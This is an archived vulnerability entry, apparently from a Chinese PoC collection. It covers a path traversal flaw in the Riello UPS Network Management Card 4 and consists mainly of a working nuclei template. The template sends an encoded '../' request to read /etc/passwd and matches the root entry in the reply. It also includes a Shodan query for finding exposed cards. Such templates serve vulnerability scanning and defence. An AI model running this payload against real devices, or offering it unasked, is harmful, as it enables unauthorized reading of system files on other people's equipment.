---
title: 'ups-network-lfi: UPS Network Management Card 4 Path Traversal'
cve: ''
severity: 高危
type: ''
vendor: riello-ups
product: UPS Network Management Card
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ups-network-lfi.yaml
biupoc_url: https://poc.biu.life/ti/lcOkXpaBl349DKMgMAIg3uE9_nnMTI_Eo_q52erTcptZujD_QHQljfAwFCQw6cBC5RIJBojOGaOpXgKX2rwdKWuZ_fhsGsn1ERtwgU9EYlml
references:
- https://www.exploit-db.com/exploits/51897
- https://www.vulncheck.com/advisories/apc-network-management-card-path-traversal-via-directory-traversal
- https://www.cvedetails.com/cve/CVE-2024-58310/
- https://github.com/advisories/GHSA-52jg-f5jh-j2wx
- https://x.com/ExploitDB/status/1769056671756902860
- https://allsafe.az/webapps-ups-network-management-card-4-path-traversal/
---

# ups-network-lfi: UPS Network Management Card 4 Path Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lcOkXpaBl349DKMgMAIg3uE9_nnMTI_Eo_q52erTcptZujD_QHQljfAwFCQw6cBC5RIJBojOGaOpXgKX2rwdKWuZ_fhsGsn1ERtwgU9EYlml) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：UPS Network Management Card
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

UPS Network Management Card version 4 suffers from a path traversal vulnerability.

## PoC

```yaml
id: ups-network-lfi

info:
  name: UPS Network Management Card 4 Path Traversal
  author: s4e-io
  severity: high
  description: |
    UPS Network Management Card version 4 suffers from a path traversal vulnerability.
  reference:
    - https://packetstormsecurity.com/files/177626/upsnmc4-traversal.txt
    - https://www.exploit-db.com/exploits/51897
  classification:
    cpe: cpe:2.3:o:riello-ups:netman_204_firmware:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: riello-ups
    product: netman_204_firmware
    shodan-query: html:"UPS Network Management Card 4"
  tags: packetstorm,ups,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - "application/octet-stream"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a0b3dd5d6dfa7cbc05469e53038c6a6969166015b20de775febffe257586df310220440ff21fa8848d162af4c9b405ccaa42c6db763f5aa9fa25931e3e86389b54e4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ups-network-lfi-ups-network-management-card-4-path-traversal.yaml`](../../pocs/2025/2025_ups-network-lfi-ups-network-management-card-4-path-traversal.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ups-network-lfi.yaml
- https://www.exploit-db.com/exploits/51897
- https://www.vulncheck.com/advisories/apc-network-management-card-path-traversal-via-directory-traversal
- https://www.cvedetails.com/cve/CVE-2024-58310/
- https://github.com/advisories/GHSA-52jg-f5jh-j2wx
- https://x.com/ExploitDB/status/1769056671756902860
- https://allsafe.az/webapps-ups-network-management-card-4-path-traversal/
